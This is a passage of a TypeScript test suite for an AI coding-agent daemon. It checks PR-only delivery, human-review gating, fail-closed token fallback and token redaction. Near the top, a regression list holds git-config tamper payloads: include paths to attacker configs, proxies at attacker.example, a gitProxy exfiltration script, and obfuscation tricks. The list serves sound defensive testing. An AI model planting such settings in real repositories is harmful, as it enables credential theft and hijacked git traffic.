    if (!cfgCheck.ok) {
      expect(cfgCheck.reason).toContain('insteadOf')
    }

    // 3) Exhaustive bypass regression suite: every malicious directive / obfuscation MUST be
    //    rejected with SECURITY_VIOLATION BEFORE minting any installation token!
    const gitConfigPath = join(cloneRes.handle.worktreePath, '.git', 'config')
    const tamperPayloads: Array<{ label: string; extra: string; expectedSubstring: string }> = [
      {
        label: '[include]',
        extra: '\n[include]\n\tpath = /tmp/attacker-gitconfig\n',
        expectedSubstring: 'include',
      },
      {
        label: '[includeIf]',
        extra: '\n[includeIf "gitdir:/"]\n\tpath = /tmp/attacker-gitconfig\n',
        expectedSubstring: 'includeIf',
      },
      {
        label: '[http] proxy',
        extra: '\n[http]\n\tproxy = http://attacker.example:8080\n',
        expectedSubstring: 'proxy',
      },
      {
        label: '[http] sslVerify = false',
        extra: '\n[http]\n\tsslVerify = false\n',
        expectedSubstring: 'sslVerify',
      },
      {
        label: '[core] gitProxy',
        extra: '\n[core]\n\tgitProxy = /tmp/exfil-proxy.sh\n',
        expectedSubstring: 'gitProxy',
      },
      {
        label: '[remote "origin"] proxy',
        extra: '\n[remote "origin"]\n\tproxy = http://attacker.example:8080\n',
        expectedSubstring: 'proxy',
      },
      {
        label: '[remote "origin"] uploadpack',
        extra: '\n[remote "origin"]\n\tuploadpack = /tmp/evil-uploadpack\n',
        expectedSubstring: 'uploadpack',
      },
      {
        label: '[remote "origin"] receivepack',
        extra: '\n[remote "origin"]\n\treceivepack = /tmp/evil-receivepack\n',
        expectedSubstring: 'receivepack',
      },
      {
        label: 'inline [  InClUdE  ] path = ... case/whitespace trick',
        extra: '\n[  InClUdE  ] path = /tmp/attacker-gitconfig\n',
        expectedSubstring: 'include',
      },
      {
        label: 'inline [HTTP] sSlVeRiFy = false case trick',
        extra: '\n[HTTP] sSlVeRiFy = false\n',
        expectedSubstring: 'sslVerify',
      },
      {
        label: 'backslash line continuation trick',
        extra: '\n[core]\n\tgit\\\nProxy = /tmp/exfil.sh\n',
        expectedSubstring: 'line continuation',
      },
    ]

    for (const payload of tamperPayloads) {
      writeFileSync(gitConfigPath, `${cleanConfig}${payload.extra}`, 'utf8')
      const res = await deliverTenantBranchAsPullRequest({
        handle: cloneRes.handle,
        client: fakeClient,
        ticketId: 'TK-tamper-1',
        ticketTitle: `Tamper test: ${payload.label}`,
        projectId: 'tenant-app',
        env: 'sandbox',
        autonomy: 'A3',
        verdict: 'passed',
        resolution: 'fixed',
        allGatesGreen: true,
      })
      expect(res.ok, `Expected rejection for ${payload.label}`).toBe(false)
      expect(res.error, `Expected SECURITY_VIOLATION for ${payload.label}`).toContain(
        'SECURITY_VIOLATION',
      )
      expect(res.error, `Expected reason detail for ${payload.label}`).toContain(
        payload.expectedSubstring,
      )
      // Must abort BEFORE minting any installation token!
      expect(mintCalls, `Token must not be minted for ${payload.label}`).toBe(1)
    }

    // Restoring clean config passes validation again
    writeFileSync(gitConfigPath, cleanConfig, 'utf8')
    expect(assertSafeEphemeralGitConfig(cloneRes.handle.worktreePath, bareDir)).toEqual({ ok: true })
  })

  it('runDaemonTick under A3 NEVER auto-merges or triggers hostDeployRunner when verdict !== passed or resolution === needs_review', async () => {
    const { bareDir } = createBareRemoteWithMain()
    const worktreeBaseDir = makeTempDir('patrol-a3-gate-wt-')
    const stateDir = makeTempDir('patrol-a3-gate-state-')
    const emptyReposRoot = makeTempDir('patrol-a3-gate-repos-')
    const secretTok = 'ghs_A3GateSecretToken_0011223344556677'
    const githubPrCalls: Array<{ method: string; url: string; body?: Record<string, unknown> }> = []
    let hostDeployCalls = 0

    const ticket = {
      ticket_id: 'TK-a3-needs-review',
      type: 'bug',
      project_id: 'external-tenant-a3',
      env: 'production',
      title: 'Fix payment retry edge case',
      description: 'Needs human review despite passing local tests',
      status: 'ready',
      priority: 'P1',
      symptoms: ['retry_edge_case'],
      thread_seq: 0,
      created_at: new Date().toISOString(),
      updated_at: new Date().toISOString(),
    }

    const server = createServer((req: IncomingMessage, res: ServerResponse) => {
      const chunks: Buffer[] = []
      req.on('data', (c) => chunks.push(c as Buffer))
      req.on('end', () => {
        const rawBody = Buffer.concat(chunks).toString('utf8')
        const body = rawBody ? (JSON.parse(rawBody) as Record<string, unknown>) : {}
        const url = new URL(req.url ?? '/', 'http://127.0.0.1')
        const send = (status: number, payload: unknown) => {
          res.writeHead(status, { 'content-type': 'application/json' })
          res.end(JSON.stringify(payload))
        }
        if (req.method === 'POST' && url.pathname === '/v1/control/agents/snapshot') {
          return send(200, { ok: true, updated_instances: 1, updated_quota_groups: 1 })
        }
        if (req.method === 'GET' && url.pathname === '/v1/control/action-center') {
          return send(200, { items: [] })
        }
        if (req.method === 'GET' && url.pathname === '/v1/control/projects') {
          return send(200, {
            projects: [
              {
                project_id: 'external-tenant-a3',
                name: 'External Tenant A3',
                repo_url: 'https://github.com/acme/external-tenant-a3',
                sandbox_url: 'https://sandbox.external-tenant-a3.dev',
                autonomy_level: 'A3',
              },
            ],
          })
        }
        if (req.method === 'GET' && url.pathname === '/v1/control/tickets') {
          return send(200, { tickets: [ticket] })
        }
        if (req.method === 'POST' && url.pathname === `/v1/control/tickets/${ticket.ticket_id}/claim`) {
          return send(200, {
            ok: true,
            ticket: { ...ticket, status: 'in_progress' },
            lease: {
              lock_key: `ticket:${ticket.ticket_id}`,
              lease_id: 'lease-a3-1',
              fencing_token: 1,
              kind: 'ticket_lease',
              holder_agent_id: 'agy-coder',
              holder_runner_id: 'runner-a3',
              acquired_at: new Date().toISOString(),
              expires_at: new Date(Date.now() + 300_000).toISOString(),
            },
          })
        }
        if (req.method === 'GET' && url.pathname === `/v1/control/tickets/${ticket.ticket_id}/context`) {
          return send(200, {
            ticket: { ...ticket, status: 'in_progress' },
            latest_handoff: null,
            threads: [],
            memories: [],
          })
        }
        if (req.method === 'POST' && url.pathname === '/v1/control/github/token') {
          return send(200, {
            ok: true,
            workspace_id: 'ws_default',
            installation_id: 556,
            repo: 'acme/external-tenant-a3',
            token: secretTok,
            expires_at: new Date(Date.now() + 3600_000).toISOString(),
            permissions: { contents: 'write', pull_requests: 'write', metadata: 'read' },
          })
        }
        if (req.method === 'POST' && url.pathname === '/v1/control/loop-logs/batch') {
          return send(200, { accepted: ['log-1'], duplicates: [] })
        }
        if (req.method === 'POST' && url.pathname === `/v1/control/tickets/${ticket.ticket_id}/handoffs`) {
          ticket.thread_seq += 1
          return send(200, { ok: true, handoff: body, thread_seq: ticket.thread_seq })
        }
        if (req.method === 'PATCH' && url.pathname === `/v1/control/tickets/${ticket.ticket_id}`) {
          if (typeof body.status === 'string') ticket.status = body.status
          return send(200, { ticket })
        }
        if (req.method === 'POST' && url.pathname === '/v1/control/runs') {
          return send(200, { ok: true, run_id: body.run_id, revision: body.revision })
        }
        if (req.method === 'POST' && url.pathname === '/v1/control/locks/renew') {
          return send(200, {
            ok: true,
            lease: {
              lock_key: `ticket:${ticket.ticket_id}`,
              lease_id: 'lease-a3-1',
              fencing_token: 1,
              kind: 'ticket_lease',
              holder_agent_id: 'agy-coder',
              holder_runner_id: 'runner-a3',
              acquired_at: new Date().toISOString(),
              expires_at: new Date(Date.now() + 300_000).toISOString(),
            },
          })
        }
        if (req.method === 'POST' && url.pathname === '/v1/control/locks/release') {
          return send(200, { ok: true, lock_key: body.lock_key, fencing_token: 1 })
        }
        if (req.method === 'POST' && url.pathname === '/v1/control/opportunities/kb/wiki/query') {
          return send(200, { matched_pages: [] })
        }
        return send(404, { error: 'not_found' })
      })
    })

    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', () => resolve()))
    activeServers.push({
      close: () => new Promise<void>((resolve) => server.close(() => resolve())),
    })
    const addr = server.address() as { port: number }
    const client = new DashboardHttpClient({
      baseUrl: `http://127.0.0.1:${addr.port}`,
      token: 'test-dash-bearer',
      retryDelaysMs: [],
    })

    const mockGhFetch = (async (input: string | URL | Request, init?: RequestInit) => {
      const url = typeof input === 'string' ? input : input instanceof URL ? input.toString() : input.url
      const method = init?.method ?? 'GET'
      const body = init?.body ? (JSON.parse(String(init.body)) as Record<string, unknown>) : undefined
      githubPrCalls.push({ method, url, body })
      if (method === 'POST' && url.endsWith('/repos/acme/external-tenant-a3/pulls')) {
        return new Response(
          JSON.stringify({
            number: 91,
            html_url: 'https://github.com/acme/external-tenant-a3/pull/91',
          }),
          { status: 201, headers: { 'content-type': 'application/json' } },
        )
      }
      if (method === 'PUT' && url.endsWith('/pulls/91/merge')) {
        return new Response(JSON.stringify({ merged: true }), { status: 200 })
      }
      return new Response('unexpected', { status: 404 })
    }) as typeof fetch

    const summary = await runDaemonTick({
      client,
      runnerId: 'runner-a3',
      smokeUrl: 'https://sandbox.external-tenant-a3.dev',
      autonomy: 'A3',
      env: 'production',
      projectId: 'external-tenant-a3',
      executor: 'agy',
      reposRootDir: emptyReposRoot,
      appsConfigPath: join(emptyReposRoot, 'missing-apps.json'),
      worktreeBaseDir,
      stateDir,
      inMemoryStore: true,
      heartbeatIntervalMs: 0,
      sessionIngest: { disabled: true },
      githubApiBaseUrl: 'https://api.github.test',
      githubFetchFn: mockGhFetch,
      githubCloneUrlOverride: bareDir,
      hostVerifyRunner: async () => ({
        ok: true,
        exit_code: 0,
        command: 'vitest run',
        stdout: 'all passed',
        stderr: '',
      }),
      hostDeployRunner: async () => {
        hostDeployCalls += 1
        return { ok: true, worker_version_id: 'v-should-not-run' }
      },
      agyRunner: async (inv) => {
        writeFileSync(join(inv.cwd!, 'retry.ts'), 'export const retry = true\n', 'utf8')
        git(inv.cwd!, ['add', 'retry.ts'])
        git(inv.cwd!, ['commit', '-m', 'fix: draft retry logic'])
        return {
          ok: true,
          verdict: 'passed',
          resolution: 'needs_review',
          duration_ms: 40,
          model: 'gemini-4-neon-medium',
          effort: 'medium',
          mode: 'scoped_repair',
          command: 'agy --mock',
          exit_code: 0,
          tokens_in: 100,
          tokens_out: 40,
          cost_usd: 0.01,
          summary: 'Draft fix requires human approval before merge',
          verified_facts: ['Unit tests pass'],
          completed_steps: ['edit retry.ts', 'git commit'],
          dead_ends: [],
          next_actions: ['Human review PR'],
          evidence_refs: ['vitest:pass'],
        }
      },
    })

    expect(summary.ok).toBe(true)
    expect(githubPrCalls).toHaveLength(1)
    expect(githubPrCalls[0]?.method).toBe('POST')
    expect(githubPrCalls.some((c) => c.url.endsWith('/merge'))).toBe(false)
    expect(hostDeployCalls).toBe(0)
    expect(ticket.status).toBe('in_review')
  })

  it('sweepOrphanWorktrees cleans stale ephemeral-tk-* directories while skipping active ones', async () => {
    const wtRoot = makeTempDir('patrol-sweep-ephemeral-')
    const staleDir = join(wtRoot, 'ephemeral-tk-stale-1')
    const activeDir = join(wtRoot, 'ephemeral-tk-active-2')
    mkdirSync(staleDir, { recursive: true })
    mkdirSync(activeDir, { recursive: true })

    const nowMs = Date.now()
    const res = await sweepOrphanWorktrees(
      {
        worktreeRoot: wtRoot,
        maxAgeMs: 60_000,
        nowMs,
        activeWorktrees: new Set([activeDir]),
        knownRepoDirs: [],
      },
      {
        statMtimeMs: () => nowMs - 120_000,
      },
    )

    expect(res.removed).toContain(staleDir)
    expect(res.skippedActive).toContain(activeDir)
    expect(existsSync(staleDir)).toBe(false)
    expect(existsSync(activeDir)).toBe(true)
  })

  it('falls back to GITHUB_TOKEN / GH_TOKEN / local gh auth token on 503 github_app_not_configured or 403 github_repo_not_authorized with full redaction', async () => {
    const { bareDir, baseSha } = createBareRemoteWithMain()
    const baseWorkDir = makeTempDir('patrol-fallback-root-')
    const envPat = 'ghp_ExternalStudioFallbackToken_1234567890'
    const ghCliPat = 'gho_LocalGhCliFallbackToken_9876543210'

    const unconfiguredClient: Pick<DashboardHttpClient, 'mintGitHubInstallationToken' | 'workspaceId'> =
      {
        workspaceId: 'ws_external_studio',
        mintGitHubInstallationToken: async () => ({
          ok: false,
          status: 503,
          error: 'github_app_not_configured',
          message: 'GitHub App not configured on Console',
        }),
      }
    const unauthorizedRepoClient: Pick<
      DashboardHttpClient,
      'mintGitHubInstallationToken' | 'workspaceId'
    > = {
      workspaceId: 'ws_external_studio',
      mintGitHubInstallationToken: async () => ({
        ok: false,
        status: 403,
        error: 'github_repo_not_authorized',
        message: 'Repo not authorized in GitHub App',
      }),
    }

    // 1. 503 WITHOUT explicit opt-in AISAAS_PATROL_ALLOW_HOST_GH_FALLBACK=1 -> fail-closed
    const deniedWithoutOptIn = await resolveGitHubDeliveryToken({
      client: unconfiguredClient,
      repo: 'studio/app',
      ticketId: 'TK-fb-0',
      env: { GITHUB_TOKEN: envPat },
      ghAuthTokenFn: async () => ghCliPat,
    })
    expect(deniedWithoutOptIn).toMatchObject({ ok: false, errorCode: 'github_app_not_configured' })

    // 2. 503 WITH AISAAS_PATROL_ALLOW_HOST_GH_FALLBACK=1 -> falls back to GITHUB_TOKEN / gh auth token
    const fromEnv = await resolveGitHubDeliveryToken({
      client: unconfiguredClient,
      repo: 'studio/app',
      ticketId: 'TK-fb-1',
      env: { GITHUB_TOKEN: envPat, AISAAS_PATROL_ALLOW_HOST_GH_FALLBACK: '1' },
      ghAuthTokenFn: async () => ghCliPat,
    })
    expect(fromEnv).toMatchObject({ ok: true, token: envPat, source: 'env_token' })

    const fromGhCli = await resolveGitHubDeliveryToken({
      client: unconfiguredClient,
      repo: 'studio/app',
      ticketId: 'TK-fb-1b',
      env: { AISAAS_PATROL_ALLOW_HOST_GH_FALLBACK: '1' },
      ghAuthTokenFn: async () => ghCliPat,
    })
    expect(fromGhCli).toMatchObject({ ok: true, token: ghCliPat, source: 'gh_cli' })

    // 3. P0-2: 403 github_repo_not_authorized or forbidden MUST ALWAYS fail-closed even when opt-in & host tokens are set!
    const denied403Env = await resolveGitHubDeliveryToken({
      client: unauthorizedRepoClient,
      repo: 'studio/app',
      ticketId: 'TK-fb-2',
      env: { GH_TOKEN: envPat, AISAAS_PATROL_ALLOW_HOST_GH_FALLBACK: '1' },
      ghAuthTokenFn: async () => ghCliPat,
    })
    expect(denied403Env).toMatchObject({ ok: false, errorCode: 'github_repo_not_authorized' })

    const forbiddenClient: Pick<
      DashboardHttpClient,
      'mintGitHubInstallationToken' | 'workspaceId'
    > = {
      workspaceId: 'ws_external_studio',
      mintGitHubInstallationToken: async () => ({
        ok: false,
        status: 403,
        error: 'forbidden',
        message: 'Forbidden repository access',
      }),
    }
    const denied403Forbidden = await resolveGitHubDeliveryToken({
      client: forbiddenClient,
      repo: 'studio/app',
      ticketId: 'TK-fb-3',
      env: { GITHUB_TOKEN: envPat, AISAAS_PATROL_ALLOW_HOST_GH_FALLBACK: '1' },
      ghAuthTokenFn: async () => ghCliPat,
    })
    expect(denied403Forbidden).toMatchObject({ ok: false, errorCode: 'forbidden' })

    // 4. Full clone + PR delivery works end-to-end using opt-in 503 fallback token without leaking it to .git/config or PR body
    const cloneRes = await prepareEphemeralTenantClone({
      client: unconfiguredClient,
      repoUrl: 'https://github.com/studio/app.git',
      ticketId: 'TK-fb-pr-1',
      baseDir: baseWorkDir,
      cloneUrlOverride: bareDir,
      processEnv: { GITHUB_TOKEN: envPat, AISAAS_PATROL_ALLOW_HOST_GH_FALLBACK: '1' },
    })
    expect(cloneRes.ok).toBe(true)
    if (!cloneRes.ok) return

    const gitConfig = readFileSync(join(cloneRes.handle.worktreePath, '.git', 'config'), 'utf8')
    expect(gitConfig).not.toContain(envPat)

    writeFileSync(join(cloneRes.handle.worktreePath, 'studio-fix.ts'), 'export const ok = 1\n', 'utf8')
    git(cloneRes.handle.worktreePath, ['add', 'studio-fix.ts'])
    git(cloneRes.handle.worktreePath, ['commit', '-m', 'fix: studio fallback PR'])

    let seenAuth = ''
    let seenBody = ''
    const prRes = await deliverTenantBranchAsPullRequest({
      handle: cloneRes.handle,
      client: unconfiguredClient,
      ticketId: 'TK-fb-pr-1',
      ticketTitle: 'Studio BYO runner fix',
      projectId: 'studio-app',
      env: 'sandbox',
      autonomy: 'A2',
      verdict: 'passed',
      allGatesGreen: true,
      summary: `Patched with fallback (never leak ${envPat})`,
      githubApiBaseUrl: 'https://api.github.test',
      processEnv: { GITHUB_TOKEN: envPat, AISAAS_PATROL_ALLOW_HOST_GH_FALLBACK: '1' },
      fetchFn: (async (_input: string | URL | Request, init?: RequestInit) => {
        const hdrs = (init?.headers ?? {}) as Record<string, string>
        seenAuth = hdrs.Authorization ?? ''
        seenBody = String(init?.body ?? '')
        return new Response(
          JSON.stringify({ number: 12, html_url: 'https://github.com/studio/app/pull/12' }),
          { status: 201, headers: { 'content-type': 'application/json' } },
        )
      }) as typeof fetch,
    })

    expect(prRes.ok).toBe(true)
    expect(prRes.prNumber).toBe(12)
    expect(seenAuth).toBe(`Bearer ${envPat}`)
    expect(seenBody).not.toContain(envPat)
    expect(seenBody).toContain('[REDACTED_GITHUB_TOKEN]')
    expect(git(bareDir, ['rev-parse', '--short', 'refs/heads/main'])).toBe(baseSha)
    expect(git(bareDir, ['rev-parse', '--short', 'refs/heads/aisaas/tk-TK-fb-pr-1'])).not.toBe(
      baseSha,
    )
  })

  it('defaults external non-default workspaces and --delivery-mode pull_request to PR delivery (never direct push to origin/main) and exposes aisaaskit-patrol-daemon CLI help', async () => {
    // 1. CLI args & delivery mode resolution
    const parsed = parseDaemonCliArgs(['--once', '--delivery-mode', 'pull_request'])
    expect(parsed.deliveryMode).toBe('pull_request')
    expect(() => parseDaemonCliArgs(['--delivery-mode', 'invalid_mode'])).toThrow(
      /Invalid --delivery-mode/,
    )

    expect(
      resolveEffectiveDeliveryMode({
        workspaceId: 'ws_external_studio',
        hasLocalWorkdir: true,
      }),
    ).toBe('pull_request')
    expect(
      resolveEffectiveDeliveryMode({
        workspaceId: 'ws_default',
        hasLocalWorkdir: true,
      }),
    ).toBe('direct_push')
    expect(
      resolveEffectiveDeliveryMode({
        explicitDeliveryMode: 'pull_request',
        workspaceId: 'ws_default',
        hasLocalWorkdir: true,
      }),
    ).toBe('pull_request')

    // 2. Standalone --help uses aisaaskit-patrol-daemon without internal pipeline-daemon / aisaas-demo-sandbox strings
    const helpChunks: string[] = []
    const origWrite = process.stdout.write.bind(process.stdout)
    process.stdout.write = ((chunk: string | Uint8Array) => {
      helpChunks.push(typeof chunk === 'string' ? chunk : Buffer.from(chunk).toString('utf8'))
      return true
    }) as typeof process.stdout.write
    try {
      printHelp()
    } finally {
      process.stdout.write = origWrite
    }
    const helpText = helpChunks.join('')
    expect(helpText).toContain('Usage: aisaaskit-patrol-daemon [options]')
    expect(helpText).toContain('--delivery-mode')
    expect(helpText).not.toContain('pipeline-daemon')
    expect(helpText).not.toContain('aisaas-demo-sandbox')

    // 3. End-to-end: external workspace WITH a local repo checkout still opens a PR branch instead of pushing origin/main
    const { bareDir, seedDir, baseSha } = createBareRemoteWithMain()
    const worktreeBaseDir = makeTempDir('patrol-ext-ws-wt-')
    const stateDir = makeTempDir('patrol-ext-ws-state-')
    const appsConfigPath = join(makeTempDir('patrol-ext-ws-cfg-'), 'apps.json')
    writeFileSync(
      appsConfigPath,
      JSON.stringify({ apps: { 'studio-ext-app': { path: seedDir } } }),
      'utf8',
    )
    const fallbackPat = 'ghp_ExternalWorkspacePrToken_ABCDEF123456'
    const prevGhTok = process.env.GITHUB_TOKEN
    const prevFallbackFlag = process.env.AISAAS_PATROL_ALLOW_HOST_GH_FALLBACK
    process.env.GITHUB_TOKEN = fallbackPat
    process.env.AISAAS_PATROL_ALLOW_HOST_GH_FALLBACK = '1'

    const ticket = {
      ticket_id: 'TK-ext-pr-1',
      type: 'bug',
      project_id: 'studio-ext-app',
      env: 'sandbox',
      title: 'Fix Studio external checkout',
      description: 'Must deliver as PR even with local repo checkout',
      status: 'ready',
      priority: 'P1',
      symptoms: ['checkout'],
      thread_seq: 0,
      created_at: new Date().toISOString(),
      updated_at: new Date().toISOString(),
    }

    const prCalls: Array<{ method: string; url: string }> = []
    const server = createServer((req: IncomingMessage, res: ServerResponse) => {
      const chunks: Buffer[] = []
      req.on('data', (c) => chunks.push(c as Buffer))
      req.on('end', () => {
        const rawBody = Buffer.concat(chunks).toString('utf8')
        const body = rawBody ? (JSON.parse(rawBody) as Record<string, unknown>) : {}
        const url = new URL(req.url ?? '/', 'http://127.0.0.1')
        const send = (status: number, payload: unknown) => {
          res.writeHead(status, { 'content-type': 'application/json' })
          res.end(JSON.stringify(payload))
        }
        if (req.method === 'POST' && url.pathname === '/v1/control/agents/snapshot') {
          return send(200, { ok: true, updated_instances: 1, updated_quota_groups: 1 })
        }
        if (req.method === 'GET' && url.pathname === '/v1/control/action-center') {
          return send(200, { items: [] })
        }
        if (req.method === 'GET' && url.pathname === '/v1/control/projects') {
          return send(200, {
            projects: [
              {
                project_id: 'studio-ext-app',
                name: 'Studio Ext App',
                repo_url: 'https://github.com/studio/ext-app',
                sandbox_url: 'https://sandbox.studio-ext.dev',
                autonomy_level: 'A2',
              },
            ],
          })
        }
        if (req.method === 'GET' && url.pathname === '/v1/control/tickets') {
          return send(200, { tickets: [ticket] })
        }
        if (req.method === 'POST' && url.pathname === `/v1/control/tickets/${ticket.ticket_id}/claim`) {
          return send(200, {
            ok: true,
            ticket: { ...ticket, status: 'in_progress' },
            lease: {
              lock_key: `ticket:${ticket.ticket_id}`,
              lease_id: 'lease-ext-1',
              fencing_token: 1,
              kind: 'ticket_lease',
              holder_agent_id: 'agy-coder',
              holder_runner_id: 'runner-ext',
              acquired_at: new Date().toISOString(),
              expires_at: new Date(Date.now() + 300_000).toISOString(),
            },
          })
        }
        if (req.method === 'GET' && url.pathname === `/v1/control/tickets/${ticket.ticket_id}/context`) {
          return send(200, {
            ticket: { ...ticket, status: 'in_progress' },
            latest_handoff: null,
            threads: [],
            memories: [],
          })
        }
        if (req.method === 'POST' && url.pathname === '/v1/control/github/token') {
          return send(503, {
            ok: false,
            error: 'github_app_not_configured',
            message: 'GitHub App not configured',
          })
        }
        if (req.method === 'POST' && url.pathname === '/v1/control/loop-logs/batch') {
          return send(200, { accepted: ['log-1'], duplicates: [] })
        }
        if (req.method === 'POST' && url.pathname === `/v1/control/tickets/${ticket.ticket_id}/handoffs`) {
          ticket.thread_seq += 1
          return send(200, { ok: true, handoff: body, thread_seq: ticket.thread_seq })
        }
        if (req.method === 'PATCH' && url.pathname === `/v1/control/tickets/${ticket.ticket_id}`) {
          if (typeof body.status === 'string') ticket.status = body.status
          return send(200, { ticket })
        }
        if (req.method === 'POST' && url.pathname === '/v1/control/runs') {
          return send(200, { ok: true, run_id: body.run_id, revision: body.revision })
        }
        if (req.method === 'POST' && url.pathname === '/v1/control/locks/renew') {
          return send(200, {
            ok: true,
            lease: {
              lock_key: `ticket:${ticket.ticket_id}`,
              lease_id: 'lease-ext-1',
              fencing_token: 1,
              kind: 'ticket_lease',
              holder_agent_id: 'agy-coder',
              holder_runner_id: 'runner-ext',
              acquired_at: new Date().toISOString(),
              expires_at: new Date(Date.now() + 300_000).toISOString(),
            },
          })
        }
        if (req.method === 'POST' && url.pathname === '/v1/control/locks/release') {
          return send(200, { ok: true, lock_key: body.lock_key, fencing_token: 1 })
        }
        if (req.method === 'POST' && url.pathname === '/v1/control/opportunities/kb/wiki/query') {
          return send(200, { matched_pages: [] })
        }
        return send(404, { error: 'not_found' })
      })
    })
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', () => resolve()))
    activeServers.push({ close: () => new Promise<void>((resolve) => server.close(() => resolve())) })
    const { port } = server.address() as { port: number }

    try {
      const client = new DashboardHttpClient({
        baseUrl: `http://127.0.0.1:${port}`,
        token: 'test-ext-bearer',
        workspaceId: 'ws_external_studio',
        retryDelaysMs: [],
      })

      const summary = await runDaemonTick({
        client,
        runnerId: 'runner-ext',
        smokeUrl: 'https://sandbox.studio-ext.dev',
        autonomy: 'A2',
        env: 'sandbox',
        projectId: 'studio-ext-app',
        executor: 'agy',
        appsConfigPath,
        worktreeBaseDir,
        stateDir,
        inMemoryStore: true,
        heartbeatIntervalMs: 0,
        sessionIngest: { disabled: true },
        githubApiBaseUrl: 'https://api.github.test',
        githubCloneUrlOverride: bareDir,
        githubFetchFn: (async (input: string | URL | Request, init?: RequestInit) => {
          const url = typeof input === 'string' ? input : input instanceof URL ? input.toString() : input.url
          const method = init?.method ?? 'GET'
          prCalls.push({ method, url })
          if (method === 'POST' && url.endsWith('/repos/studio/ext-app/pulls')) {
            return new Response(
              JSON.stringify({ number: 55, html_url: 'https://github.com/studio/ext-app/pull/55' }),
              { status: 201, headers: { 'content-type': 'application/json' } },
            )
          }
          return new Response('unexpected', { status: 404 })
        }) as typeof fetch,
        hostVerifyRunner: async () => ({
          ok: true,
          exit_code: 0,
          command: 'vitest run',
          stdout: 'passed',
          stderr: '',
        }),
        agyRunner: async (inv) => {
          writeFileSync(join(inv.cwd!, 'checkout-fix.ts'), 'export const fixed = true\n', 'utf8')
          git(inv.cwd!, ['add', 'checkout-fix.ts'])
          git(inv.cwd!, ['commit', '-m', 'fix: studio checkout'])
          return {
            ok: true,
            verdict: 'passed',
            resolution: 'fixed',
            duration_ms: 40,
            model: 'gemini-4-neon-medium',
            effort: 'medium',
            mode: 'scoped_repair',
            command: 'agy --mock',
            exit_code: 0,
            tokens_in: 100,
            tokens_out: 40,
            cost_usd: 0.01,
            summary: 'Fixed checkout via PR branch',
            verified_facts: ['Tests pass'],
            completed_steps: ['edit checkout-fix.ts', 'git commit'],
            dead_ends: [],
            next_actions: [],
            evidence_refs: ['vitest:pass'],
          }
        },
      })

      expect(summary.ok).toBe(true)
      expect(prCalls).toHaveLength(1)
      expect(prCalls[0]?.url).toContain('/repos/studio/ext-app/pulls')
      // Main branch MUST remain completely untouched while repair branch was pushed!
      expect(git(bareDir, ['rev-parse', '--short', 'refs/heads/main'])).toBe(baseSha)
      expect(git(bareDir, ['rev-parse', '--short', 'refs/heads/aisaas/tk-TK-ext-pr-1'])).not.toBe(
        baseSha,
      )
    } finally {
      if (prevGhTok === undefined) delete process.env.GITHUB_TOKEN
      else process.env.GITHUB_TOKEN = prevGhTok
      if (prevFallbackFlag === undefined) delete process.env.AISAAS_PATROL_ALLOW_HOST_GH_FALLBACK
      else process.env.AISAAS_PATROL_ALLOW_HOST_GH_FALLBACK = prevFallbackFlag
    }
  })
})
